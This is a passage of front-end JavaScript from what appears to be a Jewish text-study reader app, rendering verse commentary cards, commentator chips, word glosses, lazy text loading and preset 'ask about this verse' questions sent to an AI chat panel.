                        <div class="mt-2 space-y-1"></div>
                    </details>
                `)).join('');
        }

        let renderedCommentaryGroups = [];

        function fillCommentaryGroup(details) {
            const body = details?.querySelector(':scope > div');
            const group = renderedCommentaryGroups[Number(details?.dataset.commentaryGroup)];
            if (!body || !group || body.childElementCount) return;
            body.innerHTML = renderCommentaryGroupRefs(group);
        }

        function renderCommentaryGroupRefs(group) {
            return group.refs.map((ref) => {
                const encoded = encodeURIComponent(ref);
                const displayRef = localizeCommentaryReferenceLabel(ref);
                const textAlignClass = isRtlMode() ? 'text-end' : 'text-start';
                const refDir = isRtlMode() ? 'rtl' : 'ltr';
                return `
                    <button type="button" data-onclick="openCommentaryInline" data-onclick-arg="${encoded}" data-onclick-encoding="uri"
                        data-commentary-ref="${escapeHtml(ref)}"
                        dir="${refDir}"
                        class="commentary-ref-btn block w-full ${textAlignClass} px-3 py-2 rounded-md border border-slate-200 bg-white hover:bg-slate-100 text-sm text-slate-700 transition">
                        ${escapeHtml(displayRef)}
                    </button>
                `;
            }).join('');
        }

        // The word-meaning card above the commentary list: the gloss with up to
        // three alternatives, "No definition found", or nothing.
        function wordMeaningCardHtml(wordInfo) {
            const word = escapeHtml(wordInfo?.word || '');
            const card = (body) => `
                    <div class="rounded-lg border border-[#d7c8ad] bg-[#f2eadc] px-3 py-2">
                        <p class="text-[11px] text-[#5d4c36] font-bold">${t('shell.word_meaning')}</p>
                        ${body}
                    </div>
                `;
            if (!wordInfo?.meaning) {
                return wordInfo?.notFound
                    ? card(`<p class="text-sm text-[#4f4130] mt-1"><span class="font-semibold">${word}</span>: ${t('shell.no_definition_found')}</p>`)
                    : '';
            }
            const primaryMeaning = String(wordInfo.meaning).trim().toLowerCase();
            const altMeanings = Array.isArray(wordInfo.alternatives)
                ? wordInfo.alternatives
                    .map((value) => String(value || '').trim())
                    .filter((value) => value && value.toLowerCase() !== primaryMeaning)
                    .slice(0, 3)
                : [];
            // An English gloss under another UI language is marked lang="en"
            // (screen readers, hyphenation) rather than silently mixed in.
            const textLang = wordInfo.meaningLang && wordInfo.meaningLang !== getCurrentLanguage()
                ? ` lang="${escapeHtml(wordInfo.meaningLang)}"` : '';
            const altMarkup = altMeanings.length
                ? `<p${textLang} class="text-xs text-[#6a5842] mt-1">${altMeanings.map((value) => escapeHtml(value)).join(' · ')}</p>`
                : '';
            return card(`<p class="text-sm text-[#4f4130] mt-1"><span class="font-semibold">${word}</span>: <span${textLang}>${escapeHtml(wordInfo.meaning)}</span></p>
                        ${altMarkup}`);
        }

        function renderSelectionInsightsChooser() {
            if (!selectionInsightsBody) return;

            // "Back to list" after the reader has read on: list the verse they
            // are on now, not the one the list was first opened for. A verse the
            // reader pressed or stepped to stays: it is theirs, not the scroll's.
            if (selectionCommentaryState.mode === 'reading' && !selectionCommentaryState.pinned) {
                const liveRef = commentaryPreloader?.currentRef() || '';
                if (liveRef && liveRef !== selectionCommentaryState.readingRef) {
                    void renderReadingCommentary(liveRef);
                    return;
                }
            }

            selectionCommentaryState.activeCommentaryRef = '';

            const groupedCommentaries = selectionCommentaryState.groupedCommentaries;
            const hasWordMeaning = Boolean(selectionCommentaryState.wordInfo?.meaning);

            // If no commentaries and no word meaning, hide the section
            if ((!Array.isArray(groupedCommentaries) || !groupedCommentaries.length) && !hasWordMeaning) {
                selectionInsightsBody.innerHTML = '';
                hideSelectionInsights();
                return;
            }

            const restoreFocus = captureCommentaryFocus();
            let html = wordMeaningCardHtml(selectionCommentaryState.wordInfo);

            if (Array.isArray(groupedCommentaries) && groupedCommentaries.length) {
                html += pasukFeedHtml(groupedCommentaries);
            } else {
                html += readerAskRowHtml(selectionCommentaryState.pasukRef || selectionCommentaryState.readingRef);
            }

            selectionInsightsBody.innerHTML = html;
            selectionInsightsBody.setAttribute('aria-busy', 'false');
            wireCommentaryIntentPrefetch();
            wirePasukFeed();
            showSelectionInsights();
            selectionInsightsHint.textContent = selectionCommentaryState.mode === 'reading'
                ? t('shell.commentary_on') + ` ${readingRefLabel(selectionCommentaryState.readingRef)}`
                : t('shell.selected_text') + ` ${selectionCommentaryState.selectedText}`;
            restoreFocus();
            void hydratePasukFeed();
        }

        // ── The commentary of one verse: header, chips, feed ─────────────────
        // Every commentator the links name for the verse gets a card; the most
        // read ones also get a chip (a jump link to the card), the rest wait
        // under "More commentaries". The remembered commentator opens in full,
        // the others show three lines and a "Read more".
        const COMMENTARY_LAST_KEY = 'shelahLastCommentator';
        const COMMENTARY_FIRST_DEFAULT = 'rashi';
        const COMMENTARY_FEATURED_MAX = 12;
        const COMMENTARY_FEATURED_FALLBACK = 6;
        // The server preloads the text of this many of the most-read commentators
        // (backend/sidebar_bundle.py PRELOAD_AUTHORS).
        const COMMENTARY_BUNDLED_AUTHORS = 4;
        // Previews fetched at once after the open card, one after another.
        const COMMENTARY_EAGER_PREVIEWS = 3;
        // Height of a three-line preview (sidebar.css .cm-card__body).
        const COMMENTARY_PREVIEW_PX = 104;
        // Later commentators (and the halachic Acharonim): the chip row lists
        // the classic commentators first, then the Targum, then these.
        const COMMENTARY_LATER = new Set([
            'or hachaim', 'kli yakar', 'malbim', 'haamek davar', 'torah temimah', 'rav hirsch', 'shadal',
            'steinsaltz', 'siftei chakhamim', 'mizrachi', 'gur aryeh', 'mishnah berurah', 'magen avraham',
            'turei zahav', "ba'er hetev", 'beur hagra', "sha'arei teshuvah",
        ]);

        // The model of the feed on screen: its verse, its cards and chips.
        let pasukFeed = null;
        let pasukFeedSeq = 0;
        let pasukFeedShownRef = '';
        let commentaryFocusRow = null;
        let commentaryCardObserver = null;

        function readLastCommentator() {
            try {
                return String(localStorage.getItem(COMMENTARY_LAST_KEY) || '').toLowerCase();
            } catch {
                return '';
            }
        }

        function rememberLastCommentator(key) {
            try {
                localStorage.setItem(COMMENTARY_LAST_KEY, key);
            } catch {
                // Storage off: the choice just isn't remembered.
            }
        }

        function commentaryGroupOrder(entry) {
            if (entry.bucket === 1) return 1;
            return COMMENTARY_LATER.has(entry.base) ? 2 : 0;
        }

        // Which commentators get a chip (and the card the feed opens with), in
        // chip order, and which wait under "More commentaries".
        function buildPasukModel(grouped) {
            const entries = grouped.map((group, index) => {
                const ref = group.refs[0];
                const base = getCommentaryAuthorBase(ref).toLowerCase();
                return {
                    index,
                    group,
                    ref,
                    base,
                    key: base,
                    author: group.author,
                    bucket: commentaryBucket(ref),
                    rank: commentaryRank(base),
                };
            });
            let featured = entries.filter((entry) => Number.isFinite(entry.rank) || entry.bucket === 1);
            if (!featured.length) featured = entries.slice(0, COMMENTARY_FEATURED_FALLBACK);
            featured = featured.slice(0, COMMENTARY_FEATURED_MAX)
                .sort((a, b) => (commentaryGroupOrder(a) - commentaryGroupOrder(b)) || (a.index - b.index));
            const shown = new Set(featured);
            const rest = entries.filter((entry) => !shown.has(entry)).map((entry) => entry.group);
            const remembered = readLastCommentator() || COMMENTARY_FIRST_DEFAULT;
            const expanded = featured.find((entry) => entry.key === remembered) || featured[0];
            return {
                ref: selectionCommentaryState.pasukRef || selectionCommentaryState.readingRef || '',
                featured,
                rest,
                expandedKey: expanded.key,
                total: grouped.length,
                dropped: 0,
            };
        }

        const CARET_PATH_NEXT = 'M181.66,133.66l-80,80a8,8,0,0,1-11.32-11.32L164.69,128,90.34,53.66a8,8,0,0,1,11.32-11.32l80,80A8,8,0,0,1,181.66,133.66Z';
        const CARET_PATH_PREV = 'M165.66,202.34a8,8,0,0,1-11.32,11.32l-80-80a8,8,0,0,1,0-11.32l80-80a8,8,0,0,1,11.32,11.32L91.31,128Z';

        // The element of `root` matching `selector` whose data-cm-key is `key`.
        function commentaryByKey(root, selector, key) {
            return Array.from(root?.querySelectorAll(selector) || []).find((el) => el.dataset.cmKey === key) || null;
        }

        // Whether the commentary is on screen: the sheet is up on a phone, the
        // sidebar showing on a desktop.
        function isCommentaryPanelOpen() {
            if (!selectionInsights || selectionInsights.classList.contains('hidden')) return false;
            return isMobileViewport()
                ? Boolean(rightSidebar?.classList.contains('mobile-open'))
                : Boolean(rightSidebar) && rightSidebar.style.display !== 'none';
        }

        function commentaryRows() {
            return Array.from(document.querySelectorAll('#readerSources .segment-row[data-segment]'));
        }

        // Index of the verse the panel is about among the rows on screen, -1
        // when it has no row (a chapter-level lookup).
        function pasukRowIndex(rows = commentaryRows()) {
            const ref = selectionCommentaryState.pasukRef;
            if (commentaryFocusRow && (!ref || commentaryRefForRow(commentaryFocusRow) === ref)) {
                const index = rows.indexOf(commentaryFocusRow);
                if (index !== -1) return index;
            }
            return ref ? rows.findIndex((row) => commentaryRefForRow(row) === ref) : -1;
        }

        function pasukHeaderHtml() {
            const ref = selectionCommentaryState.pasukRef || selectionCommentaryState.readingRef;
            if (!ref) return '';
            const rows = commentaryRows();
            const index = pasukRowIndex(rows);
            const step = (action, label, path, disabled) => `
                    <button type="button" class="cm-step" data-cm-action="${action}" aria-label="${escapeHtml(label)}"${disabled ? ' disabled' : ''}>
                        <svg viewBox="0 0 256 256" width="16" height="16" fill="currentColor" aria-hidden="true"><path d="${path}"/></svg>
                    </button>`;
            return `
                <div class="cm-head">
                    ${step('prev', t('shell.previous_verse'), CARET_PATH_PREV, index <= 0)}
                    <h4 class="cm-title" dir="auto">${escapeHtml(readingRefLabel(ref))}</h4>
                    ${step('next', t('shell.next_verse'), CARET_PATH_NEXT, index === -1 || index >= rows.length - 1)}
                </div>`;
        }

        // ── Ask Sh'elah about this verse, or the words selected in it ────────
        // Four ready questions (shell.reader_ask_q_*) that open the answer panel.
        // Words the reader selected go in front as a quote, ❝words❞ question:
        // the panel shows them above the question and the server finds them in
        // the passage (backend/reading_context.py split_quote).
        const READER_ASK_ACTIONS = ['explain', 'words', 'commentaries', 'study'];
        const READER_QUOTE_OPEN = '\u275d';
        const READER_QUOTE_CLOSE = '\u275e';
        const READER_QUOTE_MAX = 300;
        // The verse a ready question was asked about: currentReadingRef()
        // hands it to that one question, whatever the panel did to the focus.
        let readerAskRef = '';

        // The question as the search bar shows it: without the quote in front.
        function questionWithoutQuote(question) {
            return String(question || '').replace(/^\u275d[^\u275e]{1,600}\u275e\s*/, '');
        }

        function readerAskQuote() {
            if (selectionCommentaryState.mode !== 'selection') return '';
            const text = String(selectionCommentaryState.selectedText || '')
                .replace(/[\u275d\u275e]/g, '')
                .replace(/\s+/g, ' ')
                .trim();
            if (text.length <= READER_QUOTE_MAX) return text;
            return `${text.slice(0, READER_QUOTE_MAX).replace(/\s+\S*$/, '')} …`;
        }

        function readerAskRowHtml(ref) {
            if (!ref) return '';
            const group = readerAskQuote()
                ? t('shell.reader_ask_group_quote')
                : t('shell.reader_ask_group', { ref: readingRefLabel(ref) });
            const buttons = READER_ASK_ACTIONS.map((action) => `
                        <button type="button" class="cm-ask__btn" data-cm-ask="${action}">${escapeHtml(t(`shell.reader_ask_${action}`))}</button>`).join('');
            return `
                <div class="cm-ask" role="group" aria-label="${escapeHtml(group)}">
                    <span class="cm-ask__label" aria-hidden="true">${escapeHtml(t('shell.reader_ask_label'))}</span>
                    <div class="cm-ask__row">${buttons}
                    </div>
                </div>`;
        }

        function askShelahAboutReading(action) {
            if (!READER_ASK_ACTIONS.includes(action)) return;
            const ref = selectionCommentaryState.pasukRef || selectionCommentaryState.readingRef;
            if (!ref) return;
            const quote = readerAskQuote();
            const asked = t(`shell.reader_ask_${quote ? 'qq' : 'q'}_${action}`, { ref: readingRefLabel(ref) });
            const question = quote ? `${READER_QUOTE_OPEN}${quote}${READER_QUOTE_CLOSE} ${asked}` : asked;
            trackEvent('reader_ask', { action, quoted: Boolean(quote) });
            readerAskRef = ref;
            void window.ShelahConversationUI?.open?.({ fresh: true, question });
        }

        function pasukCountText() {
            return pasukFeed ? t('shell.commentaries_on_this_verse', { count: pasukFeed.total - pasukFeed.dropped }) : '';
        }

        function commentarySkeletonHtml() {
            return `<div class="cm-skel" aria-hidden="true">
                        <div class="sk-reader-para" style="width:92%"></div>
                        <div class="sk-reader-para"></div>
                        <div class="sk-reader-para" style="width:68%"></div>
                    </div>`;
        }

        function pasukFeedHtml(grouped) {
            const model = buildPasukModel(grouped);
            pasukFeed = model;
            const swap = Boolean(model.ref) && pasukFeedShownRef !== model.ref;
            pasukFeedShownRef = model.ref;

            const chips = [];
            model.featured.forEach((entry, position) => {
                if (position && commentaryGroupOrder(entry) !== commentaryGroupOrder(model.featured[position - 1])) {
                    chips.push('<span class="cm-chips__sep" aria-hidden="true"></span>');
                }
                const pressed = entry.key === model.expandedKey;
                chips.push(`<button type="button" class="cm-chip" data-cm-action="chip" data-cm-key="${escapeHtml(entry.key)}" aria-pressed="${pressed}" tabindex="${pressed ? 0 : -1}">${escapeHtml(entry.author)}</button>`);
            });

            // The remembered commentator first, then the rest in chip order.
            const ordered = [
                ...model.featured.filter((entry) => entry.key === model.expandedKey),
                ...model.featured.filter((entry) => entry.key !== model.expandedKey),
            ];
            const cards = ordered.map((entry) => {
                const open = entry.key === model.expandedKey;
                const also = entry.group.refs.length > 1
                    ? `<div class="cm-card__also space-y-1">${renderCommentaryGroupRefs({ refs: entry.group.refs.slice(1) })}</div>`
                    : '';
                return `
                    <article class="cm-card" data-cm-key="${escapeHtml(entry.key)}" data-cm-ref="${escapeHtml(entry.ref)}" data-cm-state="${open ? 'expanded' : 'preview'}">
                        <h5 class="cm-card__name">${escapeHtml(entry.author)}</h5>
                        <div class="cm-card__body" data-cm-body aria-busy="true">${commentarySkeletonHtml()}</div>
                        <button type="button" class="cm-card__more" data-cm-action="more" aria-expanded="${open}" hidden>${t(open ? 'shell.show_less' : 'shell.read_more')}</button>
                        ${also}
                    </article>`;
            }).join('');

            const more = model.rest.length
                ? `<details class="cm-more space-y-1.5">
                        <summary class="cm-more__summary"><span>${t('shell.more_commentaries')}</span><span class="cm-more__count">${model.rest.length}</span></summary>
                        <div class="space-y-1.5 mt-2">${renderCommentaryChooser(model.rest)}</div>
                    </details>`
                : '';

            return `
                <div class="cm-pasuk" data-cm-root>
                    ${pasukHeaderHtml()}
                    <p class="cm-count" role="status" data-cm-count>${escapeHtml(pasukCountText())}</p>
                    ${readerAskRowHtml(selectionCommentaryState.pasukRef || selectionCommentaryState.readingRef)}
                    <div class="cm-chips" role="group" aria-label="${escapeHtml(t('shell.commentators'))}">${chips.join('')}</div>
                    <div class="cm-feed${swap ? ' cm-feed--swap' : ''}">${cards}</div>
                    ${more}
                </div>`;
        }

        // Re-render replaces the buttons; keep a keyboard user on the one they
        // were on (a step, a chip) instead of dropping them to the page.
        function captureCommentaryFocus() {
            const active = document.activeElement;
            if (!active || !selectionInsightsBody?.contains(active)) return () => { };
            const action = active.getAttribute?.('data-cm-action') || '';
            const key = active.getAttribute?.('data-cm-key') || '';
            if (!action) return () => { };
            return () => {
                const root = selectionInsightsBody.querySelector('[data-cm-root]');
                const matches = Array.from(root?.querySelectorAll(`[data-cm-action="${action}"]`) || []);
                let next = matches.find((el) => el.dataset.cmKey === key) || matches[0] || null;
                if (next?.hasAttribute('disabled')) next = root?.querySelector('.cm-chip[aria-pressed="true"]') || null;
                next?.focus?.({ preventScroll: true });
            };
        }

        function commentaryCached(ref) {
            return commentaryTextCache.get(`${ref}\u0000t`) || commentaryTextCache.get(ref) || null;
        }

        // Whether a commentary has anything to read on this verse: a verse a
        // commentator is linked to can still come back with no text.
        function commentaryHasText(data, passages) {
            const lines = Array.isArray(data?.lines) ? data.lines : [];
            const linked = passages?.size ? lines.filter((line) => passages.has(Number(line?.segment))) : [];
            const pool = linked.length ? linked : lines;
            if (pool.some((line) => normalizeDisplayText(line?.he || '') || normalizeDisplayText(line?.en || ''))) return true;
            const flat = [...(Array.isArray(data?.he) ? data.he : []), ...(Array.isArray(data?.en) ? data.en : [])];
            return flat.some((part) => normalizeDisplayText(part || ''));
        }

        function dropCommentaryCard(card) {
            if (!pasukFeed || !card?.isConnected) return;
            const key = card.dataset.cmKey;
            const wasExpanded = card.dataset.cmState === 'expanded';
            commentaryCardObserver?.unobserve(card);
            card.remove();
            commentaryByKey(selectionInsightsBody, '.cm-chip', key)?.remove();
            pasukFeed.dropped += 1;
            const count = selectionInsightsBody.querySelector('[data-cm-count]');
            if (count) count.textContent = pasukCountText();
            if (wasExpanded) {
                const next = selectionInsightsBody.querySelector('.cm-card');
                if (next) setExpandedCommentaryCard(next.dataset.cmKey, { scroll: false, remember: false });
            }
        }

        // Whether the card's text is taller than its three-line preview.
        function syncCardMoreButton(card) {
            const button = card.querySelector('[data-cm-action="more"]');
            const body = card.querySelector('[data-cm-body]');
            if (!button || !body) return;
            const expanded = card.dataset.cmState === 'expanded';
            const height = body.scrollHeight;
            // No layout (or not yet laid out): a preview may be cut, so offer
            // the button; an open card has nothing to fold back.
            const overflows = height ? height > COMMENTARY_PREVIEW_PX + 4 : !expanded;
            button.hidden = !overflows;
            button.setAttribute('aria-expanded', String(expanded));
            button.textContent = t(expanded ? 'shell.show_less' : 'shell.read_more');
        }

        function paintCommentaryCard(card, data) {
            if (!card?.isConnected || !data) return;
            const ref = card.dataset.cmRef;
            const passages = commentaryLinkedPassages.get(ref);
            if (!commentaryHasText(data, passages)) {
                dropCommentaryCard(card);
                return;
            }
            const body = card.querySelector('[data-cm-body]');
            if (!body) return;
            body.innerHTML = renderInlineCommentaryLines(data, passages);
            body.setAttribute('aria-busy', 'false');
            card.dataset.cmLoaded = '1';
            syncCardMoreButton(card);
        }

        // Fetch one card's text (the plain text first so it paints at once, the
        // translation after, when some lines lack English) and paint it. A
        // failure leaves a retry button in its place.
        async function loadCommentaryCard(card) {
            if (!card?.isConnected || card.dataset.cmLoading === '1') return;
            const ref = card.dataset.cmRef;
            const cached = commentaryCached(ref);
            if (cached) {
                paintCommentaryCard(card, cached);
                if (card.dataset.cmState === 'expanded') void translateCommentaryCard(card, cached);
                return;
            }
            card.dataset.cmLoading = '1';
            try {
                const translatedRequest = fetchCommentaryText(ref, { translate: true });
                translatedRequest.catch(() => { });
                const data = await fetchCommentaryText(ref);
                card.dataset.cmLoading = '';
                paintCommentaryCard(card, data);
                if (card.dataset.cmState === 'expanded' && data !== commentaryTextCache.get(`${ref}\u0000t`)
                    && commentaryNeedsTranslation(data)) {
                    try {
                        paintCommentaryCard(card, await translatedRequest);
                    } catch {
                        // The untranslated text is already on screen.
                    }
                }
            } catch {
                card.dataset.cmLoading = '';
                const body = card.querySelector('[data-cm-body]');
                if (body?.isConnected) {
                    body.innerHTML = `<p class="text-xs text-slate-500 italic">${t('shell.unable_to_load_commentary_text_right')}</p>`;
                    body.setAttribute('aria-busy', 'false');
                }
            }
        }

        async function translateCommentaryCard(card, data) {
            const ref = card.dataset.cmRef;
            if (!commentaryNeedsTranslation(data) || commentaryTextCache.has(`${ref}\u0000t`)) return;
            try {
                paintCommentaryCard(card, await fetchCommentaryText(ref, { translate: true }));
            } catch {
                // Keep the text that is showing.
            }
        }

        function observeCommentaryCard(card) {
            if (typeof window.IntersectionObserver !== 'function') return false;
            if (!commentaryCardObserver) {
                commentaryCardObserver = new window.IntersectionObserver((entries) => {
                    entries.forEach((entry) => {
                        if (!entry.isIntersecting) return;
                        commentaryCardObserver.unobserve(entry.target);
                        void loadCommentaryCard(entry.target);
                    });
                }, { root: rightSidebar || null, rootMargin: '240px 0px' });
            }
            commentaryCardObserver.observe(card);
            return true;
        }

        // Paint what is cached, bring the verse's commentary texts in one
        // request (only now that the panel is open), then load the open card
        // and let the previews load as they near the screen.
        async function hydratePasukFeed() {
            const root = selectionInsightsBody?.querySelector('[data-cm-root]');
            if (!root || !pasukFeed) return;
            const seq = ++pasukFeedSeq;
            const feed = pasukFeed;
            const current = () => seq === pasukFeedSeq && root.isConnected;
            commentaryCardObserver?.disconnect();

            const cards = () => Array.from(root.querySelectorAll('.cm-card'));
            const paintCached = () => cards().forEach((card) => {
                const cached = card.dataset.cmLoaded ? null : commentaryCached(card.dataset.cmRef);
                if (cached) paintCommentaryCard(card, cached);
            });
            paintCached();

            const bundled = [...feed.featured]
                .filter((entry) => Number.isFinite(entry.rank))
                .sort((a, b) => a.rank - b.rank)
                .slice(0, COMMENTARY_BUNDLED_AUTHORS)
                .some((entry) => entry.key === feed.expandedKey);
            const open = () => root.querySelector('.cm-card[data-cm-state="expanded"]');
            if (feed.ref && pasukRowIndex() !== -1 && cards().some((card) => !card.dataset.cmLoaded)) {
                const bundle = loadSidebarTexts(feed.ref).catch(() => { });
                // The open card waits for the bundle only when its text is in it.
                if (bundled && !open()?.dataset.cmLoaded) await bundle;
                if (!current()) return;
                paintCached();
            }
            if (!current()) return;

            const openCard = open();
            if (openCard) await loadCommentaryCard(openCard);
            if (!current()) return;
            await bundleSettled(feed.ref);
            if (!current()) return;
            paintCached();
            const previews = cards().filter((card) => !card.dataset.cmLoaded && card.dataset.cmLoading !== '1');
            // The first few load in turn (their text is mostly in the bundle
            // already, and a commentary with nothing to read drops out of the
            // list early); the rest load as they near the screen.
            for (const card of previews.slice(0, COMMENTARY_EAGER_PREVIEWS)) {
                if (!current()) return;
                await loadCommentaryCard(card);
            }
            previews.slice(COMMENTARY_EAGER_PREVIEWS).forEach((card) => {
                if (!observeCommentaryCard(card) && current()) void loadCommentaryCard(card);
            });
        }

        // Resolves once the verse's text bundle is in (or has failed).
        function bundleSettled(ref) {
            return (sidebarTextsInflight.get(ref) || Promise.resolve()).catch(() => { });
        }

        function setExpandedCommentaryCard(key, { scroll = true, remember = true } = {}) {
            const root = selectionInsightsBody?.querySelector('[data-cm-root]');
            const target = commentaryByKey(root, '.cm-card', key);
            if (!root || !target) return;
            root.querySelectorAll('.cm-card').forEach((card) => {
                card.dataset.cmState = card === target ? 'expanded' : 'preview';
                syncCardMoreButton(card);
            });
            root.querySelectorAll('.cm-chip').forEach((chip) => {
                const pressed = chip.dataset.cmKey === key;
                chip.setAttribute('aria-pressed', String(pressed));
                chip.tabIndex = pressed ? 0 : -1;
                if (pressed && scroll) chip.scrollIntoView?.({ block: 'nearest', inline: 'nearest', behavior: scrollBehavior('smooth') });
            });
            if (pasukFeed) pasukFeed.expandedKey = key;
            if (remember) rememberLastCommentator(key);
            void loadCommentaryCard(target);
            if (scroll) target.scrollIntoView?.({ block: 'start', behavior: scrollBehavior('smooth') });
        }

        // Left/right (mirrored in RTL), Home and End move between the chips.
        function moveCommentaryChipFocus(chip, event) {
            const chips = Array.from(chip.parentElement?.querySelectorAll('.cm-chip') || []);
            const at = chips.indexOf(chip);
            const forward = isRtlMode() ? 'ArrowLeft' : 'ArrowRight';
            const back = isRtlMode() ? 'ArrowRight' : 'ArrowLeft';
            let to = -1;
            if (event.key === forward) to = Math.min(chips.length - 1, at + 1);
            else if (event.key === back) to = Math.max(0, at - 1);
            else if (event.key === 'Home') to = 0;
            else if (event.key === 'End') to = chips.length - 1;
            if (to === -1) return;
            event.preventDefault();
            chips.forEach((other, index) => { other.tabIndex = index === to ? 0 : -1; });
            chips[to]?.focus();
            chips[to]?.scrollIntoView?.({ block: 'nearest', inline: 'nearest', behavior: scrollBehavior('smooth') });
        }

        function wirePasukFeed() {
            if (!selectionInsightsBody || selectionInsightsBody.dataset.pasukBound === '1') return;
            selectionInsightsBody.dataset.pasukBound = '1';
            selectionInsightsBody.addEventListener('click', (event) => {
                const ask = /** @type {Element} */ (event.target)?.closest?.('[data-cm-ask]');
                if (ask && selectionInsightsBody.contains(ask)) {
                    askShelahAboutReading(ask.getAttribute('data-cm-ask') || '');
                    return;
                }
                const control = /** @type {Element} */ (event.target)?.closest?.('[data-cm-action]');
                if (!control || !selectionInsightsBody.contains(control) || control.hasAttribute('disabled')) return;
                const action = control.getAttribute('data-cm-action');
                if (action === 'prev') stepCommentaryPasuk(-1);
                else if (action === 'next') stepCommentaryPasuk(1);
                else if (action === 'chip') setExpandedCommentaryCard(control.getAttribute('data-cm-key') || '');
                else if (action === 'more') {
                    const card = control.closest('.cm-card');
                    if (!card) return;
                    if (card.dataset.cmState === 'expanded') {
                        card.dataset.cmState = 'preview';
                        syncCardMoreButton(card);
                    } else {
                        setExpandedCommentaryCard(card.dataset.cmKey || '');
                    }
                }
            });
            selectionInsightsBody.addEventListener('keydown', (event) => {
                const chip = /** @type {Element} */ (event.target)?.closest?.('.cm-chip');
                if (chip) moveCommentaryChipFocus(chip, event);
            });
        }

        // Prev/next verse: the panel stays open and follows the reader's row.
        function stepCommentaryPasuk(delta) {
            const rows = commentaryRows();
            const target = rows[pasukRowIndex(rows) + delta];
            if (target) void openPasukCommentary(target, { step: true });
        }

        function clearCommentarySelectedRow() {
            document.querySelectorAll?.('.segment-row.commentary-selected')
                .forEach((row) => row.classList.remove('commentary-selected'));
        }

        function markCommentarySelectedRow(row) {
            clearCommentarySelectedRow();
            commentaryFocusRow = row || null;
            row?.classList.add('commentary-selected');
        }

        function scrollCommentaryRowIntoView(row) {
            row?.scrollIntoView?.({
                block: isMobileViewport() ? 'start' : 'nearest',
                behavior: scrollBehavior('smooth'),
            });
        }

        // The panel closed: the reader's place is the verse they were on.
        function restoreCommentaryFocus() {
            const row = commentaryFocusRow;
            clearCommentarySelectedRow();
            if (!row?.isConnected) return;
            row.setAttribute('tabindex', '-1');
            row.focus?.({ preventScroll: true });
        }

        // A verse the reader pressed (or stepped to): select it and show its
        // commentary, in the bottom sheet on a phone or the right sidebar.
        async function openPasukCommentary(row, { step = false } = {}) {
            const ref = commentaryRefForRow(row);
            if (!ref || !selectionInsightsBody) return;
            if (!step) trackEvent('commentary_open');
            markCommentarySelectedRow(row);
            const state = selectionCommentaryState;
            state.mode = 'reading';
            state.pinned = true;
            state.wordInfo = null;
            state.selectedText = '';
            state.pasukRef = ref;
            setCommentaryAvailability(true);
            showSelectionInsights();
            ensureCommentaryPreloader()?.focusRow(row);
            scrollCommentaryRowIntoView(row);

            // On a phone the sheet starts rising first and the commentary is
            // built once its first frame is on screen (see the Commentary button).
            if (isMobileViewport() && !rightSidebar?.classList.contains('mobile-open')) {
                openMobilePanel('right');
                await new Promise((resolve) => afterFirstFrame(resolve));
                if (state.pasukRef !== ref) return;
            } else if (!step) {
                revealCommentarySidebar();
                applySidebarVisibility();
            }
            await renderReadingCommentary(ref);
        }

        // A tap on the verse text (not on a link or button, not a text
        // selection, which has its own lookup).
        function handleCommentaryPasukTap(event) {
            if (appState.currentView?.type !== 'text' || !isCommentaryEligiblePrimaryText()) return;
            const target = /** @type {Element} */ (event.target);
            if (target?.closest?.('a, button, input, select, textarea, summary, [data-onclick], [role="button"]')) return;
            const row = target?.closest?.('.segment-row[data-segment]');
            if (!row || String(window.getSelection()?.toString() || '').trim()) return;
            if (isCommentaryPanelOpen() && row === commentaryFocusRow && selectionCommentaryState.mode === 'reading') return;
            void openPasukCommentary(row);
        }

        // The next verse's links, so stepping on finds them in memory.
        function prefetchAdjacentPesukim() {
            const rows = commentaryRows();
            const next = rows[pasukRowIndex(rows) + 1];
            const ref = next ? commentaryRefForRow(next) : '';
            if (ref) void fetchCommentaryLinks(ref);
        }

        function readingRefLabel(ref) {
            return localizeReferenceLabel(ref);
        }

        // ── Commentary for the verse being read ──────────────────────────────
        // Opening the sidebar without selecting anything lists the commentary
        // on the verse the reader is on -- already loaded, see
        // ensureCommentaryPreloader -- and follows them as they read on.
        let commentaryPreloader = null;

        function commentaryBaseRefForRow(row) {
            const chunkEl = row?.closest?.('.reader-source-clean[data-text-chunk-index]');
            const chunkIndex = Number.parseInt(chunkEl?.dataset?.textChunkIndex ?? '', 10);
            // Per chunk: a chapter that infinite scroll appended below the
            // first one is not window.currentTextPayload.
            const chunkRef = Number.isNaN(chunkIndex) ? '' : getCurrentTextPayloadChain()[chunkIndex]?.ref;
            return String(chunkRef || window.currentTextPayload?.ref || appState.currentView?.value || '').trim();
        }

        // The verse a link or an AI source opened (revealVerse): the passage
        // the reader came for, until they tap another one.
        let lastOpenedVerseRow = null;

        // What the reader has open, for an AI question asked beside it
        // (backend/reading_context.py): the verse they tapped or were sent
        // to, else the chapter or daf at the top of the screen. '' when no
        // text is on screen (home, a prayer, the calendar).
        function currentReadingRef() {
            // A ready question from the verse panel: that verse, for that question.
            if (readerAskRef) {
                const asked = readerAskRef;
                readerAskRef = '';
                return asked;
            }
            const readerEl = document.getElementById('readerSources');
            if (!readerEl || reader.classList.contains('hidden') || appState.currentView?.type !== 'text') return '';
            const onScreen = (row) => row?.isConnected && readerEl.contains(row);
            const verseRow = onScreen(commentaryFocusRow) ? commentaryFocusRow
                : onScreen(lastOpenedVerseRow) ? lastOpenedVerseRow : null;
            if (verseRow) return commentaryRefForRow(verseRow);
            const rows = readerEl.querySelectorAll('.segment-row[data-segment]');
            const topRow = Array.from(rows).find((row) => row.getBoundingClientRect().bottom > 80) || rows[0];
            return topRow ? commentaryBaseRefForRow(topRow) : String(window.currentTextPayload?.ref || '').trim();
        }
        window.ShelahReading = { currentRef: currentReadingRef };

        function commentaryRefForRow(row) {
            if (!row) return '';
            return buildSegmentReference(commentaryBaseRefForRow(row), row.dataset?.segment || '')
                .replace(/\s+/g, ' ')
                .trim();
        }

        function ensureCommentaryPreloader() {
            if (commentaryPreloader) return commentaryPreloader;
            const factory = window.ShelahCommentaryPreload?.createCommentaryPreloader;
            // main.js (an ES module) hasn't run yet: the next render retries.
            if (typeof factory !== 'function') return null;
            commentaryPreloader = factory({
                getScrollEl: getPrimaryScrollElement,
                resolveRef: commentaryRefForRow,
                isEligible: () => appState.currentView?.type === 'text' && isCommentaryEligiblePrimaryText(),
                // Texts and the next verse are fetched only for an open panel.
                isPanelOpen: isCommentaryPanelOpen,
                loadLinks: (ref) => requestCommentaryLinks(ref),
                // A verse with no commentary has no text to preload either.
                loadTexts: async (ref) => {
                    if (commentaryLinksCache.get(ref)) await loadSidebarTexts(ref);
                },
                onReadingRef: (ref, row) => {
